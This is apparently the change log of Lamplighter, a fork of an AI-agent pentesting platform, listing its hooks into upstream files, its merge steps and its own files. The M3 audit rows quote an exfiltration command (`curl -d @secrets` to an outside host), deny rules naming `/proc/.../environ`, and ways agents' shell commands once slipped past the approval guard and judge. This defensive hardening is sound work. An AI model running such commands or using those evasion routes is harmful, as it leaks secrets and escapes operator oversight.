# Lamplighter

Lamplighter is built on ARTEX (github.com/BaaRai/ARTEX), modified from 2026-11-22. AGPL-3.0.

This file lists every change Lamplighter makes to ARTEX's files. After `git merge upstream/main`,
go through the table of hooks: each row says what to search for and why it is there. The plan
behind these changes is [LAMPLIGHTER-PLAN.md](LAMPLIGHTER-PLAN.md).

## Names

What a person reads or sets says Lamplighter (2026-11-25, owner's decision):

- settings are `LAMPLIGHTER_*`. `config.ApplyLamplighterEnv`, first thing in `main`, copies each
  one to its `ARTEX_*` name when that is not set, so ARTEX's code reads it unchanged and an
  `ARTEX_*` name still works;
- the program is `lamplighter` (`/app/lamplighter` in the image, `./lamplighter` from a local
  build; `/app/artex` stays as a link), the Docker service and container are `lamplighter`, and
  the database and its user are `lamplighter`. `scripts/lamplighter-rename.sh` moves an install
  made with the ARTEX names.

Expect a conflict wherever an upstream merge touches the renamed lines of the README and docs:
reword ARTEX's new text the same way. These internal names stay ARTEX's, because nobody sets them
and renaming them would conflict on every merge:

- the Go module path `github.com/Autumn-27/artex` and the `cmd/artex` source directory;
- ARTEX's own build variables (`ARTEX_IMAGE`, `ARTEX_VERSION`, `ARTEX_OUTPUT`) and the `artex:local`
  base image, and ARTEX's `docker-compose.yml`, which Lamplighter no longer uses;
- the account's login subject `ARTEX` (`server/auth.go` signs tokens with it and refuses any
  other username at sign-in);
- HTTP headers (`X-ARTEX-HAR-*`, `X-Artex-Hook`) and the `X-Keenable-Title: ARTEX` header sent to
  Keenable;
- browser storage keys (`artex.locale`, `artex-update-dismissed` and others);
- text written for models rather than people, such as agent prompts.

## Hooks into ARTEX's files

| # | File | Change | Reason |
| --- | --- | --- | --- |
| 1 | `web/src/config/app-config.ts` | `name`, `copyright` and `meta.title` say Lamplighter | Name in the sidebar and the browser tab |
| 2 | `web/public/logo.svg`, `web/public/logo.png` (512 px), `web/public/logo.webp` (512 px), `web/src/app/icon.png` (192 px), `web/src/app/favicon.ico` | Replaced with a lantern, rendered from `logo.svg` at the sizes upstream uses | The old files carried the ARTEX wordmark. Upstream added `logo.webp` on 2026-11-08 (`b61306f`); it merges without conflict, so check it after every merge |
| 2 | `web/src/app/(main)/_components/sidebar/app-sidebar.tsx`, `web/src/app/(auth)/setup/page.tsx`, `web/src/app/(auth)/login/page.tsx` | `alt="Lamplighter"` on the logo `<img>`, inside upstream's `<picture>` with the WebP source | Logo's text alternative |
| 3 | `web/src/app/(auth)/login/page.tsx` | "continue using Lamplighter"; the read-only username field shows `Lamplighter` | Sign-in wording. `api.login("ARTEX", …)` is unchanged: the server requires that username |
| 3 | `web/src/app/(auth)/setup/page.tsx` | "First time using Lamplighter?" | Setup wording |
| 3 | `web/src/app/(main)/_components/sidebar/change-password-dialog.tsx` | `<b>Lamplighter</b>` as the fixed username | Shown username |
| 3 | `web/src/lib/auth.ts` | `getCurrentUser()` shows the subject `ARTEX` as `Lamplighter` | Account name in the sidebar |
| 3 | `web/src/hooks/use-current-user.ts` | `FALLBACK.name` is `Lamplighter` | Account name before the token is read |
| 4 | `web/src/app/(auth)/login/page.tsx` | Terms title, version line, preamble, Article 1 and Article 4 | Lamplighter's terms, crediting ARTEX and its authors |
| 5 | `README.md` | A Lamplighter block at the top, and ARTEX's text below it reworded: the program is called Lamplighter, clone and `cd` commands name `AES256Afro/Lamplighter`, the shields.io badges are gone, the prebuilt image, release archives, attestations and update check are named as ARTEX's, and "About this fork" names both changelogs | Credit and modification date (AGPL-3.0 section 5(a)); the README is what a person reads first. `ARTEX_*` settings and the `artex` binary, container, image and database are unchanged. Expect conflicts here on every upstream merge: take ARTEX's new text and reword it the same way |
| 6 | `web/src/app/(main)/system/notify/page.tsx` | Imports `@/lamplighter/notify-kinds`; the channel-type picker lists `shownNotifyKinds(meta.kinds)`; a new channel starts as the first shown kind, else `webhook` | Hides DingTalk, Feishu and WeCom. `_components/channel-fields.ts` and the server's registry are left alone: 12 Go test files use those kinds (the plan said four; counted again 2026-11-22), and an existing channel of a hidden kind keeps its label |
| 6 | `web/src/app/(main)/system/notify/page.tsx` | The page's description names webhook, Telegram and email instead of DingTalk, Feishu and WeCom | It described the hidden channels |
| 7 | `web/src/i18n/index.ts` | `LOCALES` lists English only; the Turkish and Chinese entries are commented out | English only. `detectLocale()` is unchanged: with only English listed it always returns `"en"`. `locales/tr.json` and `locales/zh-CN.json` stay |
| 7 | `web/scripts/i18n.test.mjs` | Three tests of Turkish and Chinese selection skip with a reason; one test appended: every saved preference and browser language gives English | Keeps `npm run test:i18n`, which CI runs, passing |
| 8 | `web/src/app/(main)/system/llm/page.tsx` | The create form starts as `openai`: the `format` state's initial value and the reset when the sheet opens; the format comment says so | Local servers (LM Studio, Ollama, vLLM) speak the OpenAI format. A stored profile with no format still opens as Anthropic |
| 9 | `web/src/app/(main)/_components/main-content.tsx` | The update banner reads "Upstream ARTEX {version} is available." | The check (opt-in, `LAMPLIGHTER_UPDATE_CHECK`) still reads BaaRai/ARTEX's releases; the banner says whose release it is |
| 10 | `extension/manifest.json`, `extension/popup.html`, `extension/background.js` | Name, title, description, popup heading, field labels, help text and the missing-settings error say Lamplighter | Browser extension's visible text. The `artex_token` storage key it names is unchanged |
| — | `web/src/app/(main)/system/settings/noise-profile-card.tsx` | The card's description says Lamplighter where it named the program | Visible text not in the plan's table |
| — | `docs/*.md` except Lamplighter's own (`LAMPLIGHTER*.md`, `HANDOFF-WINDOWS.md`), and `boxpilot/lamplighter.yaml` comments | "ARTEX" as the program's name in prose says Lamplighter. Internal names, code values (the HAR creator `ARTEX`), `ARTEX_*` settings and links to BaaRai/ARTEX are unchanged; `docs/ARCHITECTURE.md` links to `../README.md#architecture` instead of ARTEX's README | Visible text. On an upstream merge, reword a conflicting line the same way |
| — | `server/notify_api.go` | The channel test message says "a Lamplighter notification channel" | A person reads it on the receiving device |
| — | `cmd/artex/main.go` | Startup line "Lamplighter (ARTEX {version}) backend listening on …" | Shown in the container log and System → Logs; the version is ARTEX's build version |
| — | `screenshots/*.png` | Retaken from the console's demo mode (`NEXT_PUBLIC_MOCK=1`, 1600×1000, light theme, Next's dev badge removed) | The README's screenshots showed ARTEX's name and logo. To retake them, run the demo, open each page and capture at that size |
| — | `web/src/lib/mock/data.ts`, `web/src/lib/api.ts` (`mockReport`), `web/src/app/(main)/system/logs/page.tsx` (`MOCK_LOGS`) | The demo's sample report title, worker User-Agent, agent prompts and startup log line say Lamplighter | Visible in the demo and the screenshots |
| — | `web/media/dashboard.png` | Deleted | An unreferenced banner of the admin template the console was built from ("Studio Admin") |
| P1 | `server/server.go` | `Handler()` calls `s.registerLamplighterRoutes(mux)` after `registerSideRoutes` | Lamplighter's API routes, behind the same `requireAuth` |
| P1 | `server/task_llm.go` | `currentFor` asks `r.lamplighterOverride(ctx, sel)` before the agent binding | An escalated worker run resolves to the frontier profile although the worker is bound to a local one |
| P1 | `server/engine.go` | `runIntent` calls `e.lamplighterEscalate(...)` after the model_error reruns, before `stopHeartbeat()` | Escalation: reruns an empty local-tier step once on the frontier profile |
| P1 | `server/engine.go` | `runIntent` builds `repeat := e.lamplighterRepeatGuard(t.Guard.Hooks(), label, taskEmit)` and sets `steerHooks.inner` to `repeat` instead of `t.Guard.Hooks()`; its four `worker.Execute`/`ExecuteWithMessage` calls take `repeat.run(workCtx)` instead of `workCtx`; the `lamplighterEscalate` call passes `repeat` | Repeat guard: refuses, then ends, a worker run that keeps making one tool call. It ends the run through a child context that only the guard cancels, so ARTEX does not read the end as a pause or a planner kill, and escalation still applies |
| P1 | `web/src/navigation/sidebar/sidebar-items.ts` | Imports `@/lamplighter/nav` and spreads `lamplighterSystemItems` after the LLM entry | System > Model tiers in the menu |
| P1 | `server/task_llm.go` | `streamHooks`: `current` returns `r.lamplighterHostedGate(r.currentFor(ctx))` instead of `r.currentFor(ctx)` | Hosted-token cap: refuses a task's calls to hosted profiles once the task has reached the cap, before anything is sent |
| Fix | `agent/provider.go` | `TestConnection` sets `DisableBackgroundTasks: true` in its `agentcore.Options`, after a blank line and a comment so gofmt leaves ARTEX's lines alone | ARTEX passes the test an empty tool list, but norma adds `TaskOutput`, `TaskStop`, `TaskList` and `Monitor` unless this is set; a reasoning model called one instead of answering and the test failed with "the model returned no content" (see Model tiers). The test also stops offering `Monitor`, which starts a shell command, under `ModeBypass`. ARTEX's goal decomposer (`agent/goals.go`) already sets it |
| M1 | `server/workspace.go` | `wsWrite` calls `lamplighterWSWrite(cp, …)` instead of `os.MkdirAll` and `os.WriteFile`; `wsMkdir` calls `lamplighterWSMkdir(cp)`; `wsDelete` calls `lamplighterWSRemove(cp)`; `wsUpload` calls `lamplighterSaveUpload(hdr, dest)` | File manager race (audit B-1): the server is root and reopened a checked path by name inside directories the agents' executor user can write, so a symlink swapped in after the check sent an operator's edit, new folder or delete somewhere else. The helpers walk the path from the workspace root one held directory at a time and refuse a symlink. `saveUpload` stays: `server/chatupload.go` uses it |
| M1 | `traffic/traffic.go` | `Open` calls `lamplighterTightenIndexPerms(filepath.Join(dir, "_index"))` after `initIndex` | Traffic index (audit D-1): `_index` was 0755 and `index.sqlite` took the umask, so the executor user could read every task's recorded Cookie and Authorization headers. Now 0700 and 0600, as ARTEX already does for `_blobs` and the CA key |
| M1 | `agent/capture.go` | The `tool_use` and `tool_result` activities store `shown := lamplighterRedactToolText(…)` instead of the raw input and output | Passwords in the activity log (audit C-4, C-21): `save_task_credential`'s input and `list_task_credentials`' output put task passwords, sealed in `task_credentials`, into activity rows in plain text; a bbot `modules.<name>.api_key=` value did the same. The model's own context is unchanged |
| M1 | `server/server.go` | The console route calls `lamplighterConsoleHeaders(w.Header())` after `consoleHeaders` | A second Content-Security-Policy on console documents (audit B-5, in part): `img-src 'self' data: blob:; object-src 'none'; base-uri 'self'`. No `script-src` yet: the exported pages' inline scripts need build-time hashes |
| M1 | `web/src/components/markdown.tsx` | An `img` entry in `components` renders a link, `[image: alt]`, instead of an `<img>` | Markdown images (audit E-11): reports and transcripts carry text shaped by the target and the model, and an image URL is fetched when the page opens, with no click |
| M1 | `scripts/backup.sh` | `umask 077` after `set -euo pipefail`, with a comment | Backups (audit D-4): the dump and the data archive, which holds the capture CA key and the traffic index, were written 0644 |
| M2 | `update.sh` | `update_docker` sources `scripts/lamplighter-compose.sh` after the `.env` check | The Docker update (audit F-8) ran `docker compose build lamplighter` and `up -d artex` with ARTEX's compose file alone, which put plain ARTEX in place of `lamplighter:local`. The sourced file sets `COMPOSE_FILE` to both compose files unless one is already set, in the environment or in `.env` |
| M2 | `db/secrets.go` | `InitSecrets` calls `lamplighterRekey(ctx, conn, box)` before the key check | Key rotation (audit D-11): a stored secret that did not open under `secret.key` stopped startup, and ARTEX knows one key. With `LAMPLIGHTER_SECRET_KEY_PREVIOUS` set, such values are opened under that key and sealed again under the current one |
| M2 | `README.md`, `docs/OPS.md` | Backups: Lamplighter's backup and restore scripts in place of the `gunzip … \| psql` restore; OPS.md section 4 describes `LAMPLIGHTER_SECRET_KEY_PREVIOUS` | The documented restore (audit D-2, F-19) loaded a dump into a database startup had already filled: every table with rows was skipped and `psql` reported success. In OPS.md the command also read `$POSTGRES_USER` from the host shell, where it is not set |
| M3 | `intercept/argv_compound.go` | `argvCompoundMatches` reads the command through `lamplighterShellCommand(toolName, input)` instead of requiring `Bash`; the unused `encoding/json` import is gone | Argv deny and ask rules (audit C-1) read `shell_open`, `shell_send` and `Monitor`, which run shell text too |
| M3 | `intercept/intercept.go` | `Match` keeps `unchecked := lamplighterUncheckedDecision(r, …)` for the first deny or ask argv rule that cannot check the command, returns it after the loop, and returns it instead of a later allow. In `ruleMatches`, an argv allow also needs `!lamplighterAllowRefused(toolName, input)` | Fail closed (audit C-1): a command that does not parse, whose program is only known at run time, or that nests more shells than the walker follows went through every argv rule. Now it waits for the operator (timeout: deny). Allow rules (audit C-2): "always allow nmap" no longer covers `--script`, `-sC` or a run-time argument; the same for the risky flags of tcpdump, wget, curl, msfconsole, nuclei, aria2c and sqlmap |
| M3 | `intercept/closed_judge.go` | A ninth question, `QExfiltration`, at the end of `closedQuestions`; `decideClosed` calls `lamplighterExfiltrationDecision(by)` before the unknown and read-only steps, and its last line asks (`no_pentest_signal`) instead of allowing; `closedReviewVersion` is 6 | Judge (audit C-5): it had no question for sending data out, so `curl -d @secrets https://elsewhere` could pass as read-only; and a write the model did not call a pentest technique was allowed |
| M3 | `guard/guard.go` | The target-only branch calls `g.lamplighterTargetOnly(ctx, ev, cmd)` after `MatchBuiltin`; `persist` also covers `intercept.IsLamplighterApprovalTool`; persistence calls go through `LamplighterMatchPersistence` | Planner and main agent (audit C-3): the operator's deny rules now reach them (ask rules still do not, so the planner is never left waiting on an approval). `delete_assets_by_host` (audit C-6) needs an approval: it deletes from the asset library every task shares and no rule or judge saw it |
| M3 | `agent/toolrag.go` | `save_task_credential` and `list_task_credentials` in `toolRAGCore` | With `LAMPLIGHTER_TOOL_RAG` on, the tools the overview tells the worker to use could be filtered out (audit C-15) |
| M3 | `hardening/intercept-rules.sql`, `hardening/README.md` | The git rule takes `-C <dir>` and `-c <name=value>` before `clone`; the keys rule matches any `/proc/<x>/environ`; the README says the deny rules now reach the planner and the main agent | Audit F-14: `git -C /tmp clone` and `/proc/$$/environ` did not match |
| M3 | `intercept/argv_compound_test.go`, `intercept/closed_judge_test.go`, `guard/guard_test.go`, `server/target_gate_scope_test.go` | Expectations changed where ARTEX tested the old behaviour: an unchecked command may ask, `shell_open` meets argv rules, a clean non-pentest write asks, the prompt digest, and the target-only guard applies a user deny rule (one gate check fewer) | Each changed line carries a `Lamplighter:` comment |
| M4 | `server/auth.go` | `sessionOK` refuses `s.lamplighterSessionRevoked(token)`; `requireAuth` answers 415 when `!lamplighterAuthBodyOK(r)` on the exempt routes and 403 when `!s.lamplighterScopeAllows(tok, r)`; the login and change-password limiters key on `lamplighterLimitKey(clientIP(…))` | Sessions (audit B-4, E-12, B-3, B-6): sign-out now ends the token on the server; the extension's token can only send traffic; a foreign page cannot send a text/plain sign-in; an IPv6 host gets one limiter bucket per /64 |
| M4 | `server/server.go` | `cors` sets its headers only when `lamplighterCORSOrigin(r)` returns an origin | ARTEX sent `Access-Control-Allow-Origin: *` on every API response (audit B-3). The console is same-origin; only `next dev` needs CORS, and `dev.sh` sets `LAMPLIGHTER_CORS_ORIGINS` |
| M4 | `server/csrf_test.go` | `TestCookieCSRFThroughRealMux` sends its setup and sign-in bodies as `application/json` (`jsonBody`) | The sign-in routes refuse other content types now |
| M4 | `server/lamplighter_tiers.go` | `registerLamplighterRoutes` calls `s.registerLamplighterSessionRoutes(mux)` | The routes below |
| M4 | `traffic/socks5.go` | The method negotiation hands a client that is not on loopback to `lamplighterSOCKS5Remote(conn, hasUserPass)` | Audit D-12: any username and password were accepted from any address, so a non-loopback `LAMPLIGHTER_SOCKS5_ADDR` made an open proxy. Remote clients now need `LAMPLIGHTER_SOCKS5_PASSWORD` |
| M4 | `notify/email.go` | Without STARTTLS on offer, `lamplighterPlaintextAllowed(cfg, host)` decides | Audit D-23: the message went out unencrypted when no account was set. Now it needs the channel's Allow unencrypted switch, or a relay on this machine |
| M4 | `install.sh`, `dev.sh` | The local PostgreSQL container publishes `127.0.0.1:5432`; `dev.sh` runs the backend on `127.0.0.1:8787` with `LAMPLIGHTER_CORS_ORIGINS` defaulting to `*` | Audit B-7, B-8: both listened on every interface |
| M4 | `web/src/lib/auth.ts` | The token cookie is `Secure` when the console is served over https | Audit E-13 |
| M4 | `web/src/app/(main)/_components/sidebar/nav-user.tsx`, `account-switcher.tsx` | Sign out calls `signOut()` from `@/lamplighter/sessions`; the user menu gains Extension token and Sign out everywhere | Audit B-4, E-37 |
| M4 | `web/src/app/(main)/system/notify/_components/channel-fields.ts` | The email channel's `allow_plaintext` switch (Allow unencrypted), plain text like the fork's other strings | Audit D-23 |
| M4 | `extension/manifest.json`, `extension/popup.html`, `extension/popup.js` | `optional_host_permissions` instead of `host_permissions: <all_urls>`; Save asks for the Lamplighter address only; the Token field points to the menu's Extension token | Audit E-12 |
| M5 | `llmrec/llmrec.go` | `recordUsage` calls `lamplighterNoteServed(ctx, r.prof)` after the usage sink | Escalation (audit A-3) learns which profiles served a worker run, so a step the failover pool already ran on a hosted profile is not run there again |
| M6 | `.github/workflows/ci.yml` | `permissions: contents: read` at the top | Audit B-9: ARTEX's CI had no permissions block, so its jobs got the repository's default token. Its actions stay pinned by tag; Lamplighter's own workflows pin every action by commit |
| M6 | `.gitattributes` | `web/src/components/exploration-graph.tsx diff` | Audit E-14: the file holds literal NUL bytes, so git showed it as binary in diffs, logs and blame. Merges still treat it as binary, so the fork never edits the file and upstream changes to it merge cleanly; the NUL bytes are for ARTEX to replace |
| M7 | `db/finding_traffic.go` | `RecordFindingTx` starts with `in.Severity = NormalizeSeverity(in.Severity)` | Audit F-1: a finding's severity was stored as the model wrote it ("High", "info"), and every reader matched it case-sensitively |
| M7 | `report/report.go`, `report/findings.go` | The task report sets triaged findings aside (`lamplighterTriage`, `lamplighterExcludedSection`); both reports sort with `lamplighterRank`, count severities through `db.NormalizeSeverity` and fence PoC and evidence with `lamplighterCodeBlock` | Audit F-2, D-20, F-5: false positives were listed as confirmed, unknown severities sorted as critical, and a ``` in target text broke out of its code block |
| M7 | `server/server.go` | `getReport` reads findings with `lamplighterReportFindings` and asset counts with `lamplighterTaskAssetCounts`, and answers 500 when either read fails | Audit F-3, F-4: asset counts covered the whole platform (other clients' engagements), a failed read rendered "No vulnerabilities confirmed", and only the newest 1000 findings were read |
| M7 | `notify/notify.go` | `SeverityRank` lowercases first; the file imports `strings` | Audit F-1 |
| M7 | `db/task_archives.go`, `db/task_archives_restore.go` | The snapshot includes `finding_retests` (`lamplighterArchiveRetestsQuery`); restore calls `lamplighterRestoreRetests` after the finding traffic | Audit D-3: archiving deleted the retests with their findings and never saved them |
| M7 | `db/asset_dsl.go` | `!=` keeps assets with no value (`IS DISTINCT FROM`, `IS NULL OR … NOT ILIKE`, `NOT COALESCE(…)`); `ILIKE` values go through `lamplighterLikeEscape`; an unknown `field=value` parses as a field (`lamplighterLooksLikeField`) and the error says to quote text | Audit D-13, D-14 |
| M7 | `notify/render.go`, `server/notifier.go` | `TruncateHTML` ends with `lamplighterDropOpenLink(cut)`; the failed-delivery log counts deliveries pending retry, not delay groups | Audit F-11, F-13 |
| M7 | `.gitattributes` | `*.sql text eol=lf` | Audit D-19: migration checksums hash the file bytes, so a CRLF checkout would refuse a database an LF build migrated |
| M8 | `cmd/artex/main.go` | `http.Server.BaseContext` returns `baseCtx`; shutdown cancels it two seconds in (`time.AfterFunc(2*time.Second, cancelBase)`) | Audit B-10: `Shutdown` waits for requests and never cancels them, so an open console tab's event streams held it 10 s and Docker's 10 s grace killed the process before the task drain |
| M8 | `docker-compose.lamplighter.yml` | `stop_grace_period: 30s` on `artex` | Audit B-10 |
| M8 | `start.sh` | A stop during the backoff sleep ends the supervisor (the sleep runs in the background and the loop checks `stopping` first); a child a signal killed keeps its exit code; the backoff starts over after a run of a minute | Audit B-11 |
| M8 | `server/server.go` | Startup runs `go s.lamplighterRunRetention(s.ctx)` beside the notifier | Retention (audit B-16, D-10) |
| M8 | `agent/filetools.go`, `filetools_unix.go`, `filetools_other.go` | `readFile` opens with `lamplighterOpenFlags` (`O_NONBLOCK` on Unix) and reads through `lamplighterReadOpened`; `writeFile` opens with the same flags; Grep stops after `lamplighterGrepMaxBytes` and says so | Audit C-7, C-14: Read, Edit and Grep read whole files into the server, and a FIFO swapped in after the check hung a goroutine |
| M8 | `mcphttp/client.go` | Both legacy SSE line reads use `lamplighterReadSSELine`; `legacyRoundTrip` fails at once when `streamDone` is closed and its wait selects on it | Audit C-8, C-11: unbounded lines, and only one waiter learned that the stream died |
| M8 | `agent/bbot_ingest_tool.go` | A file over `scanMaxFileBytes` is refused; at most 200 intel events become facts (`lamplighterCapIntel`) and 20 errors are reported | Audit C-10 |
| M8 | `traffic/hookvm/stdlib.go` | Each `ReplaceAll`/`ReplaceAllString` checks its result's size first (`lamplighterCheckReplace*`) | Audit D-5: the result was built before the budget was charged; one dry run could exhaust the server's memory |
| M8 | `egress/egress.go` | `report` forgets a host idle for ten minutes (`lamplighterIdleHost`) | Audit C-18 |
| M8 | `server/server_mgmt.go` | The multipart exemption from the body cap needs `lamplighterUploadRoute(r)`; a skill zip entry over the cap is refused; skill overwrite goes through `lamplighterSwapSkill`; skill delete removes the files before the rows | Audit B-17, B-19 |
| M8 | `config/config.go` | `buildDSN` joins host and port with `net.JoinHostPort` | Audit B-18: an IPv6 host made an invalid URL |
| M8 | `server/decode_limit_test.go` | `TestMultipartBodyIsNotGivenTheJSONCap` posts to `/api/workspace/upload` | Only the upload routes are exempt now |
| Rename | `cmd/artex/main.go`, `cmd/artex-archive-check/main.go` | `main` starts with `config.ApplyLamplighterEnv()` | `LAMPLIGHTER_*` settings |
| Rename | `server/env_scrub.go` | `LAMPLIGHTER_SECRET_KEY_PREVIOUS` joins the scrubbed names | It is read at startup and is a secret |
| Rename | `start.sh`, `start.bat` | Run `./lamplighter` (`lamplighter.exe`), falling back to `./artex`; the log prefix is `[lamplighter]` | The program's name |
| Rename | `Dockerfile.lamplighter` | `/app/artex` becomes `/app/lamplighter`, with `/app/artex` a link to it | The program's name in the image |
| Rename | `install.sh`, `update.sh`, `reset-password.sh`, `scripts/backup.sh` | Local builds write `./lamplighter`; the Docker steps name the `lamplighter` service; database defaults are `lamplighter` | The service and database names |
| Rename | `README.md`, `CONTRIBUTING.md`, `SECURITY.md`, `docs/*.md`, `hardening/README.md`, `boxpilot/lamplighter.yaml`, `.env.example` | Settings named `LAMPLIGHTER_*`; commands name the `lamplighter` service and program | Expect conflicts on these lines at upstream merges |

Strings Lamplighter changes are plain text, not `t()` calls. The page is English only (patch 7), and
`npm run test:i18n` requires every `t()` key to exist in `tr.json` and `zh-CN.json`, which stay as
ARTEX ships them.

## Upstream merges

Each merge of `upstream/main` goes through a pull request so CI runs on it first. The
`lamplighter-upstream` workflow prepares it every Monday: it merges, runs `scripts/lamplighter-hooks.sh`
and `scripts/verify.sh`, and opens a pull request, or an issue when the merge has conflicts or no
token is set. The job that holds the token never runs the merged code. A clean merge can still break a hook (on 2026-11-23 upstream's new `logo.webp` merged
cleanly with ARTEX's logo in it), so read the hook check's result before merging.

| Date | Upstream | Commits | Conflicts and how they were resolved |
| --- | --- | --- | --- |
| 2026-11-23 | `38c7477` | 25 | Upstream shipped the logo at display size with a WebP copy (`b61306f`). `logo.png` and `icon.png` conflicted (binary): replaced with the lantern at 512 and 192 px. `logo.webp` merged cleanly but carried ARTEX's logo: replaced with the lantern. The three `<img>` lines conflicted: took upstream's `<picture>` markup with `alt="Lamplighter"`. Every hook above checked present afterwards |

## Lamplighter's own files

Upstream never edits these, so they never conflict.

| File | What it is |
| --- | --- |
| `docs/LAMPLIGHTER.md` | This file |
| `docs/LAMPLIGHTER-PLAN.md` | The fork plan, approved 2026-11-22 |
| `web/src/lamplighter/notify-kinds.ts` | The notifier kinds the page hides (patch 6) |
| `Dockerfile.lamplighter` | Patch 11: ARTEX's image plus naabu 2.7.0, tlsx 1.4.0, gau 2.2.4, Opengrep 1.33.1, testssl.sh 3.2.5, Impacket 0.13.1 and NetExec 1.5.1. The downloaded tools are pinned by SHA-256 and NetExec by commit; Impacket and NetExec's Python dependencies are pinned by version only, without hashes (audit A-16). Base images are pinned by digest (M6). A HEALTHCHECK on `GET /api/ready`, which BoxPilot waits for (Big Box, below) |
| `docker-compose.lamplighter.yml` | Patch 11, standalone since the rename: PostgreSQL (database and user `lamplighter`), ARTEX's image built by `artex-image` (scale 0), and `lamplighter:local` run as the `lamplighter` service with `LAMPLIGHTER_*` settings |
| `config/lamplighter_env.go`, `config/lamplighter_env_test.go` | The rename: `ApplyLamplighterEnv` copies `LAMPLIGHTER_*` settings to the `ARTEX_*` names the code reads, and drops the `LAMPLIGHTER_` copy of a secret |
| `scripts/lamplighter-rename.sh` | The rename: moves an install made with the ARTEX names (backup, database and user renamed in place, `.env` settings renamed, `lamplighter` service started) |
| `scripts/lamplighter-hooks.sh` | Checks every hook in the table above by a marker string, that each logo and icon file is still the lantern (git blob hash) and that no new logo-like file or `alt="ARTEX"` has appeared. Run it after every upstream merge; update it with the table |
| `.github/workflows/lamplighter-upstream.yml` | Weekly (Mondays 06:17 UTC, or by hand): merges `upstream/main` into `lamplighter/upstream-<date>`, runs the hook check and `scripts/verify.sh` with PostgreSQL, then opens a pull request (with the `LAMPLIGHTER_UPSTREAM_TOKEN` secret) or an issue. Three jobs (M6, audit A-15): `merge` hands the merge on as a git bundle, `verify` runs upstream's code with no secret, and `publish` pushes the bundle's branch with the token and runs nothing from the repository |
| `.github/workflows/lamplighter-ci.yml` | M6: on every pull request and push to `main`, the hook check and `scripts/test-lamplighter-compose.sh`, shellcheck on every tracked `*.sh`, the web `test:tamper-hooks` suite, Biome's errors in the files a pull request changes (not on upstream-merge branches), and Docker's build checks on both Dockerfiles |
| `server/lamplighter_tiers.go` | Phase 1: tier settings, the bindings a save writes, the fallback switches, the repeat limit, `GET/PUT /api/lamplighter/tiers`, and the route hook (which also registers the hosted-cap routes) |
| `server/lamplighter_escalate.go` | Phase 1: the escalation rule (`decideEscalation`), the per-run override and the engine step, which does not escalate to a hosted frontier profile once the task has reached the hosted-token cap |
| `server/lamplighter_repeat.go` | Phase 1: the repeat guard |
| `server/lamplighter_models.go` | Phase 1: Find models: fixed and added addresses, the guarded probe, profile creation |
| `server/lamplighter_hostedcap.go` | Hosted-token cap: the setting, hosted tokens from `llm_usage`, the gate (`lamplighterHostedGate`), the task's activity note, `GET/PUT /api/lamplighter/hosted-cap` |
| `server/lamplighter_test.go` | Phase 1 tests; `TestWriteLamplighterTiers` needs PostgreSQL |
| `server/lamplighter_repeat_test.go` | Repeat guard tests; `TestRepeatGuardEndsWorkerStep` and `TestRepeatGuardThenEscalation` run a worker step and need PostgreSQL |
| `server/lamplighter_hostedcap_test.go` | Hosted-token cap tests; `TestLamplighterHostedCapGate`, `TestLamplighterEscalationHostedCap` and `TestLamplighterHostedCapAPI` need PostgreSQL |
| `agent/lamplighter_conntest_test.go` | Connection-test tests: a fake OpenAI-compatible server that streams `reasoning_content`, then calls an offered tool or, offered none, answers "OK" |
| `server/lamplighter_wsroot.go`, `server/lamplighter_wsroot_test.go` | M1: the file manager's write, mkdir, remove and upload without the check-then-use gap; tests swap a directory and a file for a symlink after the check. The test file also checks the console's image policy |
| `server/lamplighter_headers.go` | M1: the console's second Content-Security-Policy |
| `traffic/lamplighter_perms.go`, `traffic/lamplighter_perms_test.go` | M1: restricts the traffic index directory and files to the server's user |
| `agent/lamplighter_redact.go`, `agent/lamplighter_redact_test.go` | M1: blanks task passwords and bbot API keys in what the activity log keeps |
| `scripts/lamplighter-backup.sh` | M2: one backup of the database (through `scripts/backup.sh`), `data/` and `keys/`. The traffic index goes in as a snapshot made with SQLite's backup call inside the `artex` container (audit A-8, D-6) |
| `scripts/lamplighter-restore.sh` | M2: restores such a backup into an empty database, after dumping the current one and moving `data/` and `keys/` aside (audit D-2) |
| `scripts/lamplighter-compose.sh` | M2: sourced by the two scripts above and by `update.sh`. `ll_env` reads one value from `.env` without sourcing the file; `COMPOSE_FILE` defaults to `docker-compose.lamplighter.yml` |
| `scripts/test-lamplighter-compose.sh` | M2: tests of `ll_env` and the `COMPOSE_FILE` default |
| `db/lamplighter_rekey.go`, `db/lamplighter_rekey_test.go` | M2: re-seals stored secrets from the previous key at startup; the test needs PostgreSQL |
| `intercept/lamplighter_gates.go`, `intercept/lamplighter_gates_test.go` | M3: the shell text of each shell tool, the unchecked-command approval, the risky flags of allow rules, the approval for `delete_assets_by_host`, the operator's deny rules for the target-only guard and the exfiltration question. The test file holds the obfuscation corpus every deny or ask rule must stop or send to the operator |
| `guard/lamplighter_guard.go` | M3: the target-only guard's deny and approval step |
| `server/lamplighter_sessions.go`, `server/lamplighter_sessions_test.go` | M4: `POST /api/auth/logout`, `POST /api/lamplighter/sessions/revoke-all`, `POST /api/lamplighter/extension-token`, the revocation list (setting `lamplighter.revoked_sessions`), the extension token's scope, the JSON-only sign-in routes, `LAMPLIGHTER_CORS_ORIGINS` and the limiter key |
| `traffic/lamplighter_socks5.go`, `traffic/lamplighter_socks5_test.go` | M4: the SOCKS5 handshake for clients off this machine (`LAMPLIGHTER_SOCKS5_PASSWORD`) |
| `notify/lamplighter_email.go`, `notify/lamplighter_email_test.go` | M4: when an email may go out unencrypted |
| `web/src/lamplighter/sessions.ts`, `web/src/lamplighter/extension-token-dialog.tsx` | M4: sign out on the server, sign out everywhere, and the extension token dialog |
| `llmrec/lamplighter_served.go` | M5: `WithServedNote`, the per-run note of the profiles that served its calls |
| `server/lamplighter_hostedcap_more.go` | M5: which profiles are hosted (format and address), the per-task hosted spend for the page, and the cap alert to the notification channels |
| `db/lamplighter_severity.go`, `db/lamplighter_severity_test.go` | M7: `NormalizeSeverity` |
| `db/lamplighter_archive.go`, `db/lamplighter_archive_test.go` | M7: archiving and restoring retests; the test needs PostgreSQL |
| `db/lamplighter_dsl.go`, `db/lamplighter_dsl_test.go` | M7: the asset filter's unknown-field and wildcard handling |
| `report/lamplighter_report.go`, `report/lamplighter_report_test.go` | M7: severity rank, triage split, the set-aside section and code fences |
| `server/lamplighter_report.go` | M7: the task report's findings (all of them, paged) and the task's own asset counts |
| `notify/lamplighter_render.go`, `notify/lamplighter_render_test.go` | M7: a truncated message never ends inside a link |
